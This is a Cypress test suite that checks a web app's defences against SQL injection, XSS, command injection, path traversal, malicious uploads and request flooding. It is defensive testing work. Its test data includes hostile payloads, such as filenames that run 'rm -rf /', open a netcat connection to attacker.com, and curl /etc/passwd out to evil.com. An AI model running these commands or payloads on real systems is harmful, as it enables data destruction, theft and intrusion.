describe('Input Validation and Injection Prevention', () => {
  describe('SQL Injection Prevention', () => {
    beforeEach(() => {
      cy.loginAsStudent()
    })

    it('should prevent SQL injection in search queries', () => {
      const sqlInjectionPayloads = [
        "'; DROP TABLE users; --",
        "' OR '1'='1",
        "' UNION SELECT * FROM users --",
        "'; INSERT INTO users (email) VALUES ('hacker@evil.com'); --",
        "' OR 1=1 --",
        "admin'--",
        "admin'/*",
        "' OR 'x'='x",
        "') OR ('1'='1",
        "' OR 1=1#"
      ]

      sqlInjectionPayloads.forEach(payload => {
        cy.visit('/dashboard')
        cy.get('[data-testid="search-input"]').clear().type(payload)
        cy.get('[data-testid="search-button"]').click()

        // Should not return unauthorized data or cause errors
        cy.get('[data-testid="search-results"]').should('not.contain', 'error')
        cy.get('[data-testid="search-results"]').should('not.contain', 'SQL')
        cy.get('[data-testid="search-results"]').should('not.contain', 'database')
      })
    })

    it('should sanitize input in project creation', () => {
      const maliciousInputs = [
        "Test'; DROP TABLE projects; --",
        "Test' OR '1'='1",
        "Test' UNION SELECT password FROM users --"
      ]

      maliciousInputs.forEach(input => {
        cy.visit('/dashboard')
        cy.get('[data-testid="create-project-button"]').click()
        
        cy.get('[data-testid="project-title-input"]').type(input)
        cy.get('[data-testid="project-description-input"]').type('Test description')
        
        cy.intercept('POST', '/api/projects', (req) => {
          // Verify that malicious SQL is not in the request
          expect(req.body.title).to.not.include('DROP TABLE')
          expect(req.body.title).to.not.include('UNION SELECT')
          expect(req.body.title).to.not.include('OR \'1\'=\'1\'')
          
          req.reply({
            statusCode: 201,
            body: { id: '1', title: req.body.title, description: req.body.description }
          })
        }).as('createProject')
        
        cy.get('[data-testid="submit-project-button"]').click()
        cy.wait('@createProject')
      })
    })

    it('should use parameterized queries for user input', () => {
      // Test that user input is properly parameterized
      cy.visit('/dashboard/timeline')
      
      cy.intercept('GET', '/api/tasks*', (req) => {
        // Check that query parameters are properly encoded
        const url = new URL(req.url)
        const searchParam = url.searchParams.get('search')
        
        if (searchParam) {
          expect(searchParam).to.not.include('--')
          expect(searchParam).to.not.include(';')
          expect(searchParam).to.not.include('UNION')
        }
        
        req.reply({ fixture: 'tasks.json' })
      }).as('getTasks')
      
      cy.get('[data-testid="task-search-input"]').type("'; DROP TABLE tasks; --")
      cy.get('[data-testid="search-tasks-button"]').click()
      
      cy.wait('@getTasks')
    })
  })

  describe('XSS Prevention', () => {
    beforeEach(() => {
      cy.loginAsStudent()
    })

    it('should prevent stored XSS in user profiles', () => {
      const xssPayloads = [
        '<script>alert("XSS")</script>',
        '<img src="x" onerror="alert(\'XSS\')">',
        '<svg onload="alert(\'XSS\')">',
        'javascript:alert("XSS")',
        '<iframe src="javascript:alert(\'XSS\')"></iframe>',
        '<body onload="alert(\'XSS\')">',
        '<div onclick="alert(\'XSS\')">Click me</div>',
        '"><script>alert("XSS")</script>',
        '\';alert(String.fromCharCode(88,83,83))//\';alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//--></SCRIPT>">\'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>'
      ]

      xssPayloads.forEach(payload => {
        cy.visit('/dashboard/settings/profile')
        
        cy.get('[data-testid="first-name-input"]').clear().type(payload)
        cy.get('[data-testid="save-profile-button"]').click()
        
        // Reload page to check for stored XSS
        cy.reload()
        
        // Should not execute JavaScript
        cy.window().then((win) => {
          // Check that no alert was triggered
          cy.stub(win, 'alert').as('windowAlert')
          expect(win.alert).to.not.have.been.called
        })
        
        // Content should be escaped/sanitized
        cy.get('[data-testid="first-name-display"]').should('not.contain', '<script>')
        cy.get('[data-testid="first-name-display"]').should('not.contain', 'javascript:')
      })
    })

    it('should prevent reflected XSS in URL parameters', () => {
      const xssPayloads = [
        '<script>alert("XSS")</script>',
        'javascript:alert("XSS")',
        '<img src=x onerror=alert("XSS")>',
        '"><script>alert("XSS")</script>'
      ]

      xssPayloads.forEach(payload => {
        cy.visit(`/dashboard?search=${encodeURIComponent(payload)}`)
        
        // Should not execute JavaScript
        cy.window().then((win) => {
          cy.stub(win, 'alert').as('windowAlert')
          expect(win.alert).to.not.have.been.called
        })
        
        // Content should be properly escaped
        cy.get('body').should('not.contain', '<script>')
      })
    })

    it('should sanitize rich text content', () => {
      cy.visit('/dashboard')
      cy.get('[data-testid="create-project-button"]').click()
      
      const maliciousHtml = `
        <p>Normal content</p>
        <script>alert('XSS')</script>
        <img src="x" onerror="alert('XSS')">
        <iframe src="javascript:alert('XSS')"></iframe>
        <div onclick="alert('XSS')">Click me</div>
      `
      
      cy.get('[data-testid="project-description-input"]').type(maliciousHtml)
      cy.get('[data-testid="project-title-input"]').type('Test Project')
      cy.get('[data-testid="submit-project-button"]').click()
      
      // Check that malicious content is sanitized
      cy.get('[data-testid="project-description"]').should('contain', 'Normal content')
      cy.get('[data-testid="project-description"]').should('not.contain', '<script>')
      cy.get('[data-testid="project-description"]').should('not.contain', 'onerror')
      cy.get('[data-testid="project-description"]').should('not.contain', 'javascript:')
    })

    it('should implement Content Security Policy', () => {
      cy.visit('/')
      
      // Check for CSP headers
      cy.window().then((win) => {
        const cspMeta = win.document.querySelector('meta[http-equiv="Content-Security-Policy"]')
        expect(cspMeta).to.exist
        
        const cspContent = cspMeta.getAttribute('content')
        expect(cspContent).to.include("default-src 'self'")
        expect(cspContent).to.include("script-src 'self'")
        expect(cspContent).to.include("style-src 'self'")
        expect(cspContent).to.not.include("'unsafe-inline'")
        expect(cspContent).to.not.include("'unsafe-eval'")
      })
    })
  })

  describe('Command Injection Prevention', () => {
    beforeEach(() => {
      cy.loginAsStudent()
    })

    it('should prevent command injection in file operations', () => {
      const commandInjectionPayloads = [
        'test.txt; rm -rf /',
        'test.txt && cat /etc/passwd',
        'test.txt | nc attacker.com 4444',
        'test.txt; wget http://evil.com/malware.sh',
        'test.txt`whoami`',
        'test.txt$(id)',
        'test.txt; curl http://evil.com/steal?data=$(cat /etc/passwd)',
        'test.txt; python -c "import os; os.system(\'rm -rf /\')"'
      ]

      commandInjectionPayloads.forEach(payload => {
        cy.visit('/dashboard/files')
        
        cy.intercept('POST', '/api/files/upload', (req) => {
          // Verify that filename is sanitized
          expect(req.body.filename).to.not.include(';')
          expect(req.body.filename).to.not.include('&&')
          expect(req.body.filename).to.not.include('|')
          expect(req.body.filename).to.not.include('`')
          expect(req.body.filename).to.not.include('$(')
          
          req.reply({
            statusCode: 200,
            body: { id: '1', filename: 'sanitized-filename.txt' }
          })
        }).as('uploadFile')
        
        cy.get('[data-testid="file-input"]').selectFile({
          contents: Cypress.Buffer.from('test content'),
          fileName: payload,
          mimeType: 'text/plain'
        })
        
        cy.wait('@uploadFile')
      })
    })

    it('should validate file paths to prevent directory traversal', () => {
      const pathTraversalPayloads = [
        '../../../etc/passwd',
        '..\\..\\..\\windows\\system32\\config\\sam',
        '/etc/passwd',
        'C:\\windows\\system32\\config\\sam',
        '....//....//....//etc/passwd',
        '..%2F..%2F..%2Fetc%2Fpasswd',
        '..%252F..%252F..%252Fetc%252Fpasswd'
      ]

      pathTraversalPayloads.forEach(payload => {
        cy.request({
          url: `/api/files/${encodeURIComponent(payload)}`,
          failOnStatusCode: false
        }).then(response => {
          expect(response.status).to.be.oneOf([400, 403, 404])
          expect(response.body).to.not.include('root:')
          expect(response.body).to.not.include('Administrator')
        })
      })
    })
  })

  describe('Input Length and Format Validation', () => {
    beforeEach(() => {
      cy.loginAsStudent()
    })

    it('should enforce maximum input lengths', () => {
      cy.visit('/dashboard')
      cy.get('[data-testid="create-project-button"]').click()
      
      // Test extremely long input
      const longString = 'A'.repeat(10000)
      
      cy.get('[data-testid="project-title-input"]').type(longString.substring(0, 1000))
      cy.get('[data-testid="project-description-input"]').type(longString)
      cy.get('[data-testid="submit-project-button"]').click()
      
      // Should show validation error for excessive length
      cy.get('[data-testid="title-error"]').should('contain', 'too long')
      cy.get('[data-testid="description-error"]').should('contain', 'too long')
    })

    it('should validate email format strictly', () => {
      const invalidEmails = [
        'invalid-email',
        '@domain.com',
        'user@',
        'user..user@domain.com',
        'user@domain',
        'user@.domain.com',
        'user@domain..com',
        'user name@domain.com',
        'user@domain .com',
        '<script>alert("xss")</script>@domain.com'
      ]

      invalidEmails.forEach(email => {
        cy.visit('/auth/signup')
        
        cy.get('[data-testid="email-input"]').clear().type(email)
        cy.get('[data-testid="signup-button"]').click()
        
        cy.get('[data-testid="email-error"]').should('contain', 'Invalid email')
      })
    })

    it('should validate numeric inputs', () => {
      cy.visit('/dashboard/settings/profile')
      
      const invalidNumbers = [
        'abc',
        '123abc',
        '12.34.56',
        '1e10',
        'Infinity',
        'NaN',
        '-Infinity'
      ]

      invalidNumbers.forEach(number => {
        cy.get('[data-testid="phone-number-input"]').clear().type(number)
        cy.get('[data-testid="save-profile-button"]').click()
        
        cy.get('[data-testid="phone-error"]').should('contain', 'Invalid phone number')
      })
    })

    it('should validate date inputs', () => {
      cy.visit('/dashboard/timeline')
      cy.get('[data-testid="add-task-button"]').click()
      
      const invalidDates = [
        '2024-13-01', // Invalid month
        '2024-02-30', // Invalid day
        '2024/02/01', // Wrong format
        'invalid-date',
        '2024-02-01T25:00:00', // Invalid time
        '1900-01-01', // Too old
        '2100-01-01'  // Too far in future
      ]

      invalidDates.forEach(date => {
        cy.get('[data-testid="task-due-date-input"]').clear().type(date)
        cy.get('[data-testid="submit-task-button"]').click()
        
        cy.get('[data-testid="due-date-error"]').should('be.visible')
      })
    })
  })

  describe('File Upload Security', () => {
    beforeEach(() => {
      cy.loginAsStudent()
      cy.visit('/dashboard/files')
    })

    it('should validate file types', () => {
      const maliciousFiles = [
        { name: 'malware.exe', type: 'application/x-executable' },
        { name: 'script.bat', type: 'application/x-bat' },
        { name: 'virus.scr', type: 'application/x-screensaver' },
        { name: 'trojan.com', type: 'application/x-msdownload' },
        { name: 'backdoor.pif', type: 'application/x-pif' }
      ]

      maliciousFiles.forEach(file => {
        cy.get('[data-testid="file-input"]').selectFile({
          contents: Cypress.Buffer.from('malicious content'),
          fileName: file.name,
          mimeType: file.type
        })

        cy.get('[data-testid="file-type-error"]').should('contain', 'File type not allowed')
      })
    })

    it('should scan file content for malicious patterns', () => {
      const maliciousContent = `
        #!/bin/bash
        rm -rf /
        curl http://evil.com/steal?data=$(cat /etc/passwd)
        python -c "import os; os.system('rm -rf /')"
      `

      cy.get('[data-testid="file-input"]').selectFile({
        contents: Cypress.Buffer.from(maliciousContent),
        fileName: 'script.txt',
        mimeType: 'text/plain'
      })

      cy.get('[data-testid="malicious-content-warning"]').should('be.visible')
      cy.get('[data-testid="malicious-content-warning"]').should('contain', 'potentially dangerous content')
    })

    it('should enforce file size limits', () => {
      // Create a large file (simulated)
      const largeContent = 'x'.repeat(100 * 1024 * 1024) // 100MB

      cy.get('[data-testid="file-input"]').selectFile({
        contents: Cypress.Buffer.from(largeContent),
        fileName: 'large-file.txt',
        mimeType: 'text/plain'
      })

      cy.get('[data-testid="file-size-error"]').should('contain', 'File too large')
    })

    it('should prevent zip bomb attacks', () => {
      // Simulate zip bomb detection
      cy.intercept('POST', '/api/files/upload', (req) => {
        if (req.body.filename.includes('bomb.zip')) {
          req.reply({
            statusCode: 400,
            body: { error: 'Suspicious archive detected' }
          })
        } else {
          req.reply({
            statusCode: 200,
            body: { id: '1', filename: req.body.filename }
          })
        }
      }).as('uploadFile')

      cy.get('[data-testid="file-input"]').selectFile({
        contents: Cypress.Buffer.from('PK\x03\x04'), // ZIP file signature
        fileName: 'bomb.zip',
        mimeType: 'application/zip'
      })

      cy.wait('@uploadFile')
      cy.get('[data-testid="error-message"]').should('contain', 'Suspicious archive')
    })
  })

  describe('API Input Validation', () => {
    beforeEach(() => {
      cy.loginAsStudent()
    })

    it('should validate JSON structure', () => {
      const malformedJson = [
        '{"title": "Test", "description":}', // Missing value
        '{"title": "Test" "description": "Test"}', // Missing comma
        '{"title": "Test", "description": "Test",}', // Trailing comma
        'not-json-at-all',
        '{"title": "Test", "nested": {"invalid": }}' // Nested malformed
      ]

      malformedJson.forEach(json => {
        cy.request({
          method: 'POST',
          url: '/api/projects',
          body: json,
          headers: { 'Content-Type': 'application/json' },
          failOnStatusCode: false
        }).then(response => {
          expect(response.status).to.equal(400)
          expect(response.body.error).to.contain('Invalid JSON')
        })
      })
    })

    it('should validate required fields', () => {
      const incompleteData = [
        {}, // Empty object
        { title: '' }, // Empty title
        { description: 'Test' }, // Missing title
        { title: null, description: 'Test' }, // Null title
        { title: undefined, description: 'Test' } // Undefined title
      ]

      incompleteData.forEach(data => {
        cy.request({
          method: 'POST',
          url: '/api/projects',
          body: data,
          failOnStatusCode: false
        }).then(response => {
          expect(response.status).to.equal(400)
          expect(response.body.error).to.contain('required')
        })
      })
    })

    it('should validate data types', () => {
      const invalidTypes = [
        { title: 123, description: 'Test' }, // Number instead of string
        { title: 'Test', description: true }, // Boolean instead of string
        { title: 'Test', description: 'Test', startDate: 'not-a-date' }, // Invalid date
        { title: 'Test', description: 'Test', priority: 'INVALID' } // Invalid enum
      ]

      invalidTypes.forEach(data => {
        cy.request({
          method: 'POST',
          url: '/api/projects',
          body: data,
          failOnStatusCode: false
        }).then(response => {
          expect(response.status).to.equal(400)
          expect(response.body.error).to.contain('Invalid')
        })
      })
    })
  })

  describe('Rate Limiting and DoS Prevention', () => {
    beforeEach(() => {
      cy.loginAsStudent()
    })

    it('should implement rate limiting for API endpoints', () => {
      // Make rapid requests to test rate limiting
      const requests = []
      for (let i = 0; i < 100; i++) {
        requests.push(
          cy.request({
            url: '/api/projects',
            failOnStatusCode: false
          })
        )
      }

      cy.wrap(Promise.all(requests)).then(responses => {
        const rateLimitedResponses = responses.filter(r => r.status === 429)
        expect(rateLimitedResponses.length).to.be.greaterThan(0)
      })
    })

    it('should prevent request flooding', () => {
      // Simulate request flooding
      const floodRequests = []
      for (let i = 0; i < 1000; i++) {
        floodRequests.push(
          cy.request({
            method: 'POST',
            url: '/api/projects',
            body: { title: `Flood ${i}`, description: 'Flood test' },
            failOnStatusCode: false
          })
        )
      }

      cy.wrap(Promise.all(floodRequests)).then(responses => {
        // Should be blocked after a certain number of requests
        const blockedResponses = responses.filter(r => r.status === 429 || r.status === 503)
        expect(blockedResponses.length).to.be.greaterThan(900) // Most should be blocked
      })
    })

    it('should implement request size limits', () => {
      const largePayload = {
        title: 'Test',
        description: 'x'.repeat(10 * 1024 * 1024) // 10MB description
      }

      cy.request({
        method: 'POST',
        url: '/api/projects',
        body: largePayload,
        failOnStatusCode: false
      }).then(response => {
        expect(response.status).to.be.oneOf([413, 400]) // Payload too large
      })
    })
  })
})